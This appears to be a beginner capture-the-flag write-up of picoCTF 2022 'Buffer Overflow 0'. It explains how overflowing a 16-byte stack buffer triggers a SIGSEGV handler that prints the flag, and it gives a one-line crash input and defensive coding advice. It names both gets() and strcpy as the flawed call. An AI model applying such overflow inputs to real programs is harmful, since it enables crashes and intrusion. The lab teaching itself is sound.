---
title: "picoCTF 2022 — Buffer Overflow 0"
description: "Educational binary analysis notes for picoCTF 2022 Buffer Overflow 0: understanding SIGSEGV signal handlers and why unsafe gets() crashes programs."
pubDate: "2026-10-01"
slug: "picoctf-2022-buffer-overflow-0"
category: "Pwn"
series: "picoctf"
seriesOrder: 54
difficulty: "Beginner"
tags: ["picoctf", "pwn", "buffer-overflow", "gdb"]
officialUrl: "https://play.picoctf.org/"
comments: true
readingTime: 3
---

# picoCTF 2022 — Buffer Overflow 0

Halloo **SuiiKawaii** dessu!! The friendliest intro to C stack bounds and signal handlers: **picoCTF 2022 — Buffer Overflow 0**!

![Suisei](/assets/images/picoctf/suisei-8.gif)

## Task

Audit `vuln.c`: the program registers `signal(SIGSEGV, sigsegv_handler)` (which prints the picoGym flag) and copies user input via an unbounded `strcpy` into a 16-byte stack buffer.

---

## A little bit of Theory

- Writing more than 16 bytes into `buf2[16]` overwrites the saved frame pointer and return address on the stack.
- When `vuln()` returns to an invalid address (e.g., `0x41414141`), the OS raises **`SIGSEGV`**, triggering the registered `sigsegv_handler()`!

---

## Solution

```bash
# Inspect vuln.c to verify buffer length (16 bytes) and signal handler
python3 -c 'print("A" * 28)' | ./vuln
```
Supplying ~28 characters cleanly triggers `SIGSEGV` inside the isolated lab instance and invokes the challenge's `sigsegv_handler`.

---

## Troubleshooting & Defense

- Real-world C defense: replace `gets()` and `strcpy()` with `fgets()` and `strncpy()` / `strlcpy()`, and compile with `-fstack-protector-strong`.

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
